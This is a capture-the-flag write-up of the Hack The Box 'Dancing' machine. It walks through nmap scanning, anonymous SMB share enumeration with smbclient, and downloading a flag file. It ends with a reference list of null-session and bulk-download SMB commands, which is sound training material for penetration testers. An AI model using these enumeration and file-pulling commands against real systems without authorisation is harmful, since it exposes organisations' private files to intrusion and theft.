# Dancing — Hack The Box (Starting Point)

**OS:** Windows  
**Difficulty:** Very Easy  
**IP:** 10.129.12.23  

---

## Summary

Dancing is a very easy Windows machine from the HTB Starting Point track. It demonstrates **SMB (Server Message Block) enumeration** and the risks of misconfigured file shares. The target exposes an SMB share called `WorkShares` that allows anonymous access (no password required). Inside the share, a user's folder contains the flag file. This machine teaches the fundamentals of SMB enumeration, which is one of the most common services found in Active Directory environments.

---

## Attack Chain

```
Nmap Scan → SMB on port 445
  → List shares with smbclient -L -N (no password)
    → WorkShares accessible anonymously
      → Browse to James.P folder → download flag.txt
```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.12.23
```

| Port | Service | Notes |
|------|---------|-------|
| 135 | MSRPC | Microsoft Remote Procedure Call |
| 139 | NetBIOS-SSN | NetBIOS Session Service |
| 445 | SMB | Microsoft-DS (Server Message Block) |

All three ports are standard for a Windows machine with file sharing enabled.

### SMB Share Enumeration

List all available shares without providing a password (`-N` = null session / no password):

```bash
smbclient -L 10.129.12.23 -N
```

Output:
```
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
WorkShares      Disk
```

| Share | Access | Description |
|-------|--------|-------------|
| ADMIN$ | Denied | Administrative share — requires admin credentials |
| C$ | Denied | Default share mapping to C:\ drive — requires admin credentials |
| IPC$ | Allowed | Inter-Process Communication — used for RPC, limited use |
| **WorkShares** | **Allowed** | **Custom share — accessible without authentication** |

The `WorkShares` share is accessible without any credentials — this is a misconfiguration.

---

## Exploitation — Anonymous SMB Access

### Connect to the WorkShares Share

```bash
smbclient \\\\10.129.12.23\\WorkShares -N
```

The `-N` flag tells smbclient not to prompt for a password (null authentication).

### Browse and Download

```bash
smb: \> ls
  .                                   D        0  Mon Mar 29 04:22:01 2021
  ..                                  D        0  Mon Mar 29 04:22:01 2021
  Amy.J                               D        0  Mon Mar 29 05:08:24 2021
  James.P                             D        0  Thu Jun  3 04:38:03 2021

smb: \> cd James.P
smb: \James.P\> ls
  .                                   D        0  Thu Jun  3 04:38:03 2021
  ..                                  D        0  Thu Jun  3 04:38:03 2021
  flag.txt                            A       32  Mon Mar 29 05:26:57 2021

smb: \James.P\> get flag.txt
smb: \James.P\> exit
```

### Read the Flag

```bash
cat flag.txt
```

---

## Flags

| Flag | Method |
|------|--------|
| flag.txt | Anonymous SMB access → WorkShares → James.P\flag.txt |

---

## Useful SMB Commands Reference

### Enumeration

```bash
# List shares (null session)
smbclient -L <TARGET> -N

# List shares with credentials
smbclient -L <TARGET> -U 'username%password'

# NetExec (modern replacement for CrackMapExec)
nxc smb <TARGET>                           # basic info
nxc smb <TARGET> --shares                  # list shares
nxc smb <TARGET> --shares -u '' -p ''      # null session shares
```

### File Operations

```bash
# Connect to a share
smbclient \\\\<TARGET>\\<SHARE> -N

# Inside smbclient:
ls                    # list files
cd <directory>        # change directory
get <file>            # download file
put <file>            # upload file
mget *                # download all files
recurse ON; mget *    # download all files recursively
```

---

## Key Takeaways

- **SMB Anonymous Access** — Misconfigured SMB shares that allow null-session access are a common finding in penetration tests. Always try `-N` (no password) when enumerating SMB shares
- **Default Administrative Shares** — `ADMIN$`, `C$`, and `IPC$` are created by default on Windows machines. Access to `ADMIN$` or `C$` indicates local administrator privileges
- **SMB Enumeration is Essential** — SMB (port 445) is one of the most important services in Active Directory networks. It is often the first service to enumerate and can reveal shares, users, groups, and password policies
- **smbclient vs nxc** — `smbclient` provides an interactive FTP-like interface for browsing shares. NetExec (`nxc`) is better for automated enumeration across multiple hosts. Use both during assessments
- **File Share Permissions** — In a real environment, finding an open share like `WorkShares` could expose sensitive documents, source code, credentials, or backup files. This is a frequent finding in internal penetration tests
